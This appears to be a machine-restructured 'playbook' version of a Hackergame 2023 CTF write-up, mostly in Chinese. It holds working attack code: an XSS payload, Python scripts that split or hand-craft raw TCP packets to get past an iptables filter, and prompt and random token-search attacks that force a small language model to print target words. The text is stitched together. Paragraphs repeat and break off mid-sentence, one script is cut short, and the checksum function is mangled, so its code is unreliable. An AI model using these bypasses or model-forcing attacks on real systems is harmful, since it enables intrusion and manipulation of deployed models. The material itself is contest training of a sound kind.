# ranwen

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E68EC214688EA73D`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/ranwen/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/ranwen/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

本篇 Writeup 原文发表于 我的博客 ，欢迎各位去围观。 本人废话比较多，请各位理解。可以在博客使用目录跳转等功能，获得更好的阅读体验。

## Concept

本篇 Writeup 原文发表于 我的博客 ，欢迎各位去围观。 本人废话比较多，请各位理解。可以在博客使用目录跳转等功能，获得更好的阅读体验。

## Objective

Reproduce the documented solution for ranwen and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 0x06 组委会模拟器
- 0x0A HTTP 集邮册
- You Are Smart
- Accepted

## Tools

curl, python, pwntools, file, wireshark, git, docker, gmpy2, sage

## Phases

### analysis: 0x06 组委会模拟器

这题是我比较靠后做的一道题。因为题目简单，但是感觉写起来有点麻烦（不想写 js，但是如果用 py 去写的话又得维护 session）。 最后还是写了 js，直接在浏览器控制台上执行。直接大力定时扫描 DOM，然后模拟点击。

```js
function work()
{
let sm=document.querySelectorAll(".fakeqq-message__bubble");
let rex=/hack\[.*\]/g;
for(let i of sm)
{
    if(i.innerText.match(rex))
    {
        let flag=i.innerText.match(rex)[0];
        console.log(flag);
        i.click();
    }
}
}
setInterval(work,1000);
```

### analysis: 0x0A HTTP 集邮册

比较有意思的题，基本思路是对着 MDN 搞。看看每个状态码都是什么情况下会触发，然后去构造触发条件。 https://developer.mozilla.org/en-US/docs/Web/HTTP/Status/100 但是这么搞还是不太行，进阶思路是对着 nginx 源码搞。因为有一部分状态码 nginx 实现并不标准，或者说有一部分也没有实现，参考源码可以节省大量的试 payload 时间。https://github.com/nginx/nginx/blob/master/src/http/ngx_http_request.h#L92 先看一下中间那个支线任务，要求返回的内容不能以 HTTP Code 开头。如果有人用 curl 获取过非 http 协议的地址的话，不难发现原来还有一个叫 HTTP 0.9 的协议。这是在 HTTP 标准出来之前就已经实现了的，只是后来才被强行加了个版本号。这个协议核心内容就是，没有 Header，包括返回的 HTTP 状态码的头部。而 nginx 恰好还实现了这个根本没人用的协议。 payload: 我们再看主线任务。我实现的 12 个状态码

**Expected:** GET / \r\n\r\n

### analysis: You Are Smart

随便设计点 prompt 就好。当然这个模型比较小，所以让直接让他重复不太行。但把他写成故事形式就不难补出要补的东西。具体输入没存，但我印象里好像和题解的几乎一模一样（反正就是构造一些重复）。

**Expected:** A: you are smart B: you are smart A: you are smart B: you are smart A:

### analysis: Accepted

这个词应该还是比较多出现的，所以继续考虑构造 prompt。考虑面向数据集构造，我们把数据集下下来后，发现大量的 accepted 都出现在什么 He She 之后，因此我们考虑带上这些词，然后去枚举其他字符，应该很快就能出来。 使用aaeU He就行，还挺靠前的。

```python
cs=string.ascii_letters+string.digits+string.punctuation
print(cs)

cnt=0
for i in product(cs,repeat=4):
    inp="".join(i)+" He"
    resp=predict(inp)
    if "accepted" in resp:
        print(inp)
        break
    cnt+=1
    if cnt%100==0:
        print(cnt)
```

### analysis: Hackergame & 🐮

这两问做题方法是基本一致的，但是第二问明显要更难一些。 这主要是因为 hackergame 会被 tokenizer 拆分成 h acker game。这三个部分都挺常见的。注意到前面的 h 比较短，在实践中可能通常会和其他字符一块组成一个更长的 token。而🐮会被拆分成三个 token，我也不知道这玩意到底是怎么编码的，反正就是数据集中只出现了少量次数（没错这个纯英文故事数据集里面既有中文还有 emoji），这就导致很难构造出一个选择概率遥遥领先的情况，因为我们要造的 token 可能和其他的稀有 token 在模型里面没什么差异。 再考虑做法。稍微试一下就发现，这个模型拿来补全故事太笨了，显然这两个题不能用 prompt 攻击了。我们考虑直接进行神经网络攻击。一个正经做法是梯度攻击，但这玩意比较麻烦我也懒得研究。但无论如何，既然要搞梯度攻击，那肯定要先看看，这个模型的输出是怎么从一个神经网络输出变成 token 序列的。 我们看一下 transformer 的代码，再随便测试一下，不难发现，模型是一个一个 token 生成的，而每次生成都会执行 model.forward ，并从

```python
import time

from transformers import AutoModelForCausalLM, AutoTokenizer
from itertools import product
import string
import torch
import random
import math
import numpy as np
import json

f=open("TinyStories-33M/tokenizer.json","r")
x=json.load(f)
f.close()
word2int=x["model"]["vocab"]
int2word={v:k for k,v in word2int.items()}

print(time.time())

model = AutoModelForCausalLM.from_pretrained("./TinyStories-33M").eval()
tokenizer = AutoTokenizer.from_pretrained("./TinyStories-33M")

#check using gpu

device=torch.device("cuda:0" if torch.cuda.is_available() else "cpu")
# device="cpu"
print(device)
model.to(device)
torch.set_grad_enabled(False)
model.requires_grad_(False)

print(time.time())

def predict(message):
    model_inputs = tokenizer.encode(message, return_tensors="pt").to(device)
    # print(model_inputs)
    model_outputs = model.generate(
        model_inputs,
        max_new_tokens=30,
        # max_new_tokens=30,
        num_beams=1,
        pad_token_id=tokenizer.eos_token_id,
    )
    model_outputs = model_outputs[0, len(model_inputs[0]) :]
    model_output_text = tokenizer.decode(model_outputs, skip_special_tokens=True)
    return model_output_text

def predict_raw(raw_message):
    model_inputs = torch.tensor([raw_message]).to(device)
    model_outputs = model.generate(
        model_inputs,
        max_new_tokens=30,
        num_beams=1,
        pad_token_id=tokenizer.eos_token_id,
    )
    model_outputs = model_outputs[0, len(raw_message) :]
    return model_outputs

def encodem(message):
    model_inputs = tokenizer.encode(message, return_tensors="pt")
    return model_inputs

def decodem(outputs):
    model_output_text = tokenizer.decode(outputs, skip_special_tokens=True)
    return model_output_text

# cs=string.ascii_letters+string.digits+string.punctuation
# print(cs)

def my_predict_raw(raw_message):#num=1
    if isinstance(raw_message, torch.Tensor):
        model_inputs = raw_message.to(device)
    else:
        model_inputs = torch.tensor([raw_message]).to(device)
    model_outputs = model.forward(model_inputs)
    score = model_outputs.logits[:, -1, :]
    ids=torch.argmax(score,dim=1)
    return int(ids[0])

def topkv(lex,k=5):
    u=[float(x) for x in lex]
    u.sort(reverse=True)
    return u[:k]

def myp(lis):
    return " ".join(["%7.4f"%x for x in lis])

res=[9619, 1061, 813, 1463, 556, 416, 513, 6847, 7850, 2248, 487, 663, 262, 6094, 8590, 2206, 4882, 608, 37, 2170, 4662, 47336, 796, 261, 887, 653, 548, 257, 27925, 5084, 1236, 1667, 2074]

basevec=torch.tensor(res)

print(len(basevec))

veccnt=64#for 6G vram

rdcnt=1

TARGETA=8582
# TARGETA=12520
TARGETB=238
TARGETC=106
# TARGETA=71
# TARGETB=10735

# TARGETA=1169
# TARGETB=4701

lscore=(-50,-50)
lsinp=None
lsres=None
scorew=(20,20,20)
refscore=-1145141919810

batchcnt=0
imprcnt=0

while True:
    if lsres==(TARGETA,TARGETB,TARGETC):
        print("FOUND",lscore,lsres,lsinp)
        break
    # isinit=lsinp==None
    isinit=True
    vec=[list(basevec)] if isinit else []
    for i in range(veccnt-int(isinit)):
        nv=list(basevec)
        for j in range(rdcnt):
            pos=random.randint(0,32)
            # deltv=random.randint(-100,100)
            scales=(nv[pos]/1000)
            scales=max(scales,1)
            deltav=np.random.normal(0.0,50.0*scales)
            deltav=max(-500.0*scales,min(500.0*scales,deltav))
            deltav=int(deltav)
            if deltav==0:
                deltav=random.randint(-500,500)
            tv=nv[pos]+deltav
            tv=(tv-1)%50254+1
            # if not (0 < tv < 50256):
                # continue
            nv[pos]=tv
        vec.append(nv)
    tvec1=torch.tensor(vec).to(device)
    ret1=model(tvec1)

    expt1=torch.tensor([TARGETA]*veccnt).to(device)
    tvec2=torch.cat((tvec1,expt1.unsqueeze(1)),dim=1)
    ret2=model(tvec2)

    expt2=torch.tensor([TARGETB]*veccnt).to(device)
    tvec3=torch.cat((tvec2,expt2.unsqueeze(1)),dim=1)
    ret3=model(tvec3)
    
    scorex1=ret1.logits[:,-1,TARGETA]
    scorex2=ret2.logits[:,-1,TARGETB]
    scorex3=ret3.logits[:,-1,TARGETC]
    uscore=(torch.log(torch.softmax(ret1.logits[:,-1,:],dim=1)[:,TARGETA]).detach()*1+
            torch.log(torch.softmax(ret2.logits[:,-1,:],dim=1)[:,TARGETB]).detach()*1+
            torch.log(torch.softmax(ret3.logits[:,-1,:],dim=1)[:,TARGETC]).detach()*1)
    maxv=int(torch.argmax(uscore,dim=0))
    fmvec=[int(x) for x in vec[maxv]]
    mscore=float(uscore[maxv])
    maxv1=int(torch.argmax(scorex1,dim=0))
    maxv2=int(torch.argmax(scorex2,dim=0))
    maxv3=int(torch.argmax(scorex3,dim=0))
    mscore1=float(scorex1[maxv])
    mscore2=float(scorex2[maxv])
    mscore3=float(scorex3[maxv])
    lres1=int(torch.argmax(ret1.logits[maxv,-1,:]))
    lres2=int(torch.argmax(ret2.logits[maxv,-1,:]))
    lres3=int(torch.argmax(ret3.logits[maxv,-1,:]))
    rxans1=float(ret1.logits[maxv,-1,lres1])
    rxans2=float(ret2.logits[maxv,-1,lres2])
    rxans3=float(ret3.logits[maxv,-1,lres3])
    print(("W %.4f
```

**Expected:** output.

### analysis: Hackergame & 🐮 (command 2)

这两问做题方法是基本一致的，但是第二问明显要更难一些。 这主要是因为 hackergame 会被 tokenizer 拆分成 h acker game。这三个部分都挺常见的。注意到前面的 h 比较短，在实践中可能通常会和其他字符一块组成一个更长的 token。而🐮会被拆分成三个 token，我也不知道这玩意到底是怎么编码的，反正就是数据集中只出现了少量次数（没错这个纯英文故事数据集里面既有中文还有 emoji），这就导致很难构造出一个选择概率遥遥领先的情况，因为我们要造的 token 可能和其他的稀有 token 在模型里面没什么差异。 再考虑做法。稍微试一下就发现，这个模型拿来补全故事太笨了，显然这两个题不能用 prompt 攻击了。我们考虑直接进行神经网络攻击。一个正经做法是梯度攻击，但这玩意比较麻烦我也懒得研究。但无论如何，既然要搞梯度攻击，那肯定要先看看，这个模型的输出是怎么从一个神经网络输出变成 token 序列的。 我们看一下 transformer 的代码，再随便测试一下，不难发现，模型是一个一个 token 生成的，而每次生成都会执行 model.forward ，并从

Documented artifact:
!"---- PMual evenernorn moviesmission-------- Open their vs
 channels followilyention ag by 3itial river labff its the towoz deter breatountF typoursmeasures =on Butitionvery aafety democrann mar consider

**Expected:** output.

### analysis: 0x0F 🪐 流式星球

题目给了一个直接按像素和帧拍平编码的视频数据的 numpy 数组，并去掉了末尾很少的随机字节避免直接被整除分析。首先一个帧多高不重要，我们总可以竖向全拼到一块然后剪辑。而看一个帧多宽，我们枚举一下就行了。注意到如果原始图片中出现了竖向纹理，则当我们帧宽不对时，竖向纹理会变成斜向纹理。我们利用这个性质，写个脚本试一下，不难试出宽度 427，之后再输出高一点，不难看出帧高 759。之后我们拆一下帧，不难发现 flag就在最后。

```python
import gmpy2
import numpy as np
from PIL import Image

f=open("video.bin","rb")
a=f.read()
f.close()

print(len(a))

lines=2000

# for i in range(10,1000):
#     lis=list(a[:i*lines*3])
#     lis=np.array(lis,dtype=np.uint8)
#     lis=lis.reshape((lines,i,3))
#     lis=Image.fromarray(lis)
#     lis.save(f"tmp/img{i}.png")
#     print(i)

weight=427
lines=759
print(weight)

lis=list(a[:weight*lines*3])
lis=np.array(lis,dtype=np.uint8)
lis=lis.reshape((lines,weight,3))
lis=Image.fromarray(lis)
lis.save(f"<REDACTED_FLAG>.png")

frames=len(a)//(weight*lines*3)

for i in range(frames):
    lis=list(a[i*weight*lines*3:(i+1)*weight*lines*3])
    lis=np.array(lis,dtype=np.uint8)
    lis=lis.reshape((lines,weight,3))
    lis=Image.fromarray(lis)
    lis.save(f"frame/img{i}.png")
```

### analysis: 0x10 🪐 低带宽星球

题目给你了一个三色旗的 flag，要求你压缩成一个很小的文件。其中拿到最后一个 flag 需要压缩到 50B。题目图片也没什么特殊的，非常简单的 1024x1024 有三个竖向分区的纯色图（颜色也没有什么特征，就是随机的 RGB）。 第一问只要压缩到 2KB，没什么难度，随便找个png压缩软件就行。 重点在第二问。显然我们要从比较程序入手了。然而最终只差了一点点就做出来了，， 比较程序用的是 libvips 这个库。比较程序本身看起来没有什么问题（谁知道怎么真有问题），因此我们从这个库入手。读一下代码，并不是所有图片格式都可以使用 from_buffer （显然）。能使用的格式插件应该含有 is_a_buffer 函数。我们直接搜索一下，看看哪些插件有这个函数： 注意到一些比较上古的格式（png jpg 之类的）基本都是位图压缩存储方案。显然位图再怎么压，也不可能压得这么小。 jpeg 之类的就更拉了。而矢量图（如 svg）格式看起来是比较合适的，但他们要写出来还是会有很多的冗余字符。 我们不妨聚焦到现代图片格式上。显然像 heif 里面可能会用到的格式里面，有一些可变 chunk s

Documented artifact:
webp
tiff
svg
spng
rad
poppler
png
pdfium
nsgif
magick7
magick6
jxl
jpeg
jp2k
heif

### analysis: 0x10 🪐 低带宽星球 (command 2)

题目给你了一个三色旗的 flag，要求你压缩成一个很小的文件。其中拿到最后一个 flag 需要压缩到 50B。题目图片也没什么特殊的，非常简单的 1024x1024 有三个竖向分区的纯色图（颜色也没有什么特征，就是随机的 RGB）。 第一问只要压缩到 2KB，没什么难度，随便找个png压缩软件就行。 重点在第二问。显然我们要从比较程序入手了。然而最终只差了一点点就做出来了，， 比较程序用的是 libvips 这个库。比较程序本身看起来没有什么问题（谁知道怎么真有问题），因此我们从这个库入手。读一下代码，并不是所有图片格式都可以使用 from_buffer （显然）。能使用的格式插件应该含有 is_a_buffer 函数。我们直接搜索一下，看看哪些插件有这个函数： 注意到一些比较上古的格式（png jpg 之类的）基本都是位图压缩存储方案。显然位图再怎么压，也不可能压得这么小。 jpeg 之类的就更拉了。而矢量图（如 svg）格式看起来是比较合适的，但他们要写出来还是会有很多的冗余字符。 我们不妨聚焦到现代图片格式上。显然像 heif 里面可能会用到的格式里面，有一些可变 chunk s

```bash
./cjxl -q 100 test.png -e 9 -g 3 -I 100 -E 0 test.jxl -P 4
```

### flag_recovery: 0x11 Komm, süsser Flagge

非常好计算机网络题目。 我们要知道 iptables 是针对数据包执行策略的。 对于第一问，显然这是经典 "TCP粘包" 问题。TCP 是不对单个数据包做任何保证的，只对数据流做保证。因此我们可以把请求拆成两个包分别发送，使其都不包含 POST 的完整串。需要手搓一下 raw tcp。 对于第二问，需要看什么 u32 过滤规则，看起来有点痛苦。算了我们先试试第一问的 payload 吧。发现它过了！ 其实过了是很正常的。因为这题本来就是假设 TCP 包头是定长的，只会检测固定位置的值不含 P，而本地发的时候很容易就带上什么 option（反正抓包能看到，jurisdiction忘了），然后包头变长，绕过检测。 对于第三问，就很麻烦了。我们上网先搜一下 iptables string 中的 from 和 to，分别是从什么开始的。不难看到一个问答，说是直接从原始包头开始的。这意味着我们发的包头里面，必须含有 GET / HTTP 这个长度为10的串，而这也意味着我们的 SYN 请求也需要带。显然我们要搓 raw socket 来模拟 TCP 了。 这块就比较麻烦了。因为 Windows

```python
import socket
import time

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
# IP="{target_ip}"
IP="{target_ip}"
PORT=18081

s.connect((IP,PORT))
s.send(b"PO")
time.sleep(1)
s.send(b"ST / HTTP/1.1\r\n")
s.send(b"Host: {target_ip}:18080\r\n")
s.send(b"Content-Length: 100\r\n")
s.send(b"Content-Type: application/x-www-form-urlencoded\r\n")
s.send(b"\r\n")
s.send(b"211:114514\r\n")

print(s.recv(1024))
```

### flag_recovery: 0x11 Komm, süsser Flagge (command 2)

非常好计算机网络题目。 我们要知道 iptables 是针对数据包执行策略的。 对于第一问，显然这是经典 "TCP粘包" 问题。TCP 是不对单个数据包做任何保证的，只对数据流做保证。因此我们可以把请求拆成两个包分别发送，使其都不包含 POST 的完整串。需要手搓一下 raw tcp。 对于第二问，需要看什么 u32 过滤规则，看起来有点痛苦。算了我们先试试第一问的 payload 吧。发现它过了！ 其实过了是很正常的。因为这题本来就是假设 TCP 包头是定长的，只会检测固定位置的值不含 P，而本地发的时候很容易就带上什么 option（反正抓包能看到，jurisdiction忘了），然后包头变长，绕过检测。 对于第三问，就很麻烦了。我们上网先搜一下 iptables string 中的 from 和 to，分别是从什么开始的。不难看到一个问答，说是直接从原始包头开始的。这意味着我们发的包头里面，必须含有 GET / HTTP 这个长度为10的串，而这也意味着我们的 SYN 请求也需要带。显然我们要搓 raw socket 来模拟 TCP 了。 这块就比较麻烦了。因为 Windows

```python
import socket
import time
import random

import socket
import struct

def calc_checksum(msg):
    if len(msg) % 2 == 1:
        msg += b'\0'
    s = 0
    # loop taking 2 characters at a time
    for i in range(0, len(msg), 2):
        w = (msg[i]) + ((msg[i+1]) >16) + (s & 0xffff)
    s=~s & 0xffff
    s=s>>8 | (s<<8 & 0xff00)
    return s

def make_ip(proto, srcip, dstip, ident=54321,tlen=10,checksum=0xb670):
    saddr = socket.inet_aton(srcip)
    daddr = socket.inet_aton(dstip)
    ihl_ver = (4 << 4) | 5
    tlen=40+tlen
    prec=struct.pack('!BBHHHBBH4s4s' , 
                       ihl_ver, 0, tlen, ident, 0x4000, 64, proto, 0, saddr, daddr)
    checksum=calc_checksum(prec)
    prec=struct.pack('!BBHHHBBH4s4s' , 
                       ihl_ver, 0, tlen, ident, 0x4000, 64, proto, checksum, saddr, daddr)
    return prec

def make_tcp(srcport, dstport, payload,srcip,dstip, seq=0, ackseq=0,
             fin=False, syn=True, rst=False, psh=False, ack=False, urg=False,
             window=5840,checksum=0x0db0):
    offset_res = ((5+3) << 4) | 0
    flags = (fin | (syn << 1) | (rst << 2) | 
             (psh <<3) | (ack << 4) | (urg << 5))
    data1=struct.pack('!HHLLBBH', 
                       srcport, dstport, seq, ackseq, offset_res, 
                       flags, window)
    data2=struct.pack('!HH',0,0)
    tcplen=len(data1)+len(data2)+len(payload)
    saddr = socket.inet_aton(srcip)
    daddr = socket.inet_aton(dstip)
    checksum=calc_checksum(struct.pack('!4s4sBBH',saddr,daddr,0,socket.IPPROTO_TCP,tcplen)+data1+data2+payload)
    data2=struct.pack('!HH',checksum,0)
    return data1+data2

srcip='{target_ip}'

dstip='{target_ip}'
srcport=random.randint(10000,20000)#no port reuse
dstport=18082
payload = b'GET / HTTP\x00\x00'
#iptables -A OUTPUT -p tcp --sport 10000:20000 --tcp-flags RST RST -j DROP

# s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0800))
s.bind(("hgovpn-guest",0))

ip = make_ip(socket.IPPROTO_TCP, srcip, dstip,tlen=len(payload))
tcp = make_tcp(srcport, dstport, payload,srcip,dstip)
packet = ip +tcp + payload
s.send(packet)

#response, addr = s.recvfrom(65535)
#response_id = struct.unpack('!H', response[4:6])

while True:
    data,fr=s.recvfrom(65536)
    if len(data)<35:
        continue
    flag=data[33]
    if flag!=0x12:#SYN+ACK
        continue
    payload=b'GET / HTTP\x00\x00'+b'POST / HTTP/1.1\r\nHost: {target_ip}:18080\r\n'
    payload+=b"Content-Length: 100\r\n"
    payload+=(b"Content-Type: application/x-www-form-urlencoded\r\n")
    payload+=(b"\r\n")
    payload+=(b"211:114514\r\n")
    ackseq=struct.unpack('!L',data[24:28])[0]
    ip=make_ip(socket.IPPROTO_TCP,srcip,dstip,tlen=len(payload))
    tcp=make_tcp(srcport,dstport,payload,srcip,dstip,seq=1,ackseq=ackseq+1,ack=True,syn=False)
    packet=ip+tcp+payload
    s.send(packet)

    print(data.hex())
```

### analysis: 0x14 微积分计算小练习 2.0

不是特别难的 XSS 题，不过我还是做了一阵，还是我太菜了。 点开网页，我们不难发现 XSS 点：我们写入的评论是以直接拼接的方式写到文末的 js 内的，之后再由 js 写入 DOM。经过简单的测试，我们可以直接使用 "+x+" 的方式来写入任意内容或者执行函数。但问题是怎么执行函数。题目给的条件限得比较死，直接使用括号或者反引号均不行，而用更复杂的方法的话很难不爆长度限制。但同时结合题目条件，我们可以开一个外部的网页服务器，不难猜出这个要具体执行的脚本可以由外部写入（这样顺便还能绕字符限制）。XSS 中有一个经典的方法，就是 location.href="javascript:alert()" ，这块我们也可以使用。注意到题目中过滤了点，但其实没什么乱用，我们可以使用 location["href"] 访问。因此在网页上发送一个 "+[location["href"]=x]+" 就可以执行。注意到运算符优先级问题，我们需要把他包起来。 不过这样还是太长了。而且我们还没有解决怎么传入 x 的问题。经过随意的测试，发现直接用 location=x 就可以进行跳转。那么我们就只需要解决怎么

Documented artifact:
"+[location=name]+"

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/ranwen/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/ranwen/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
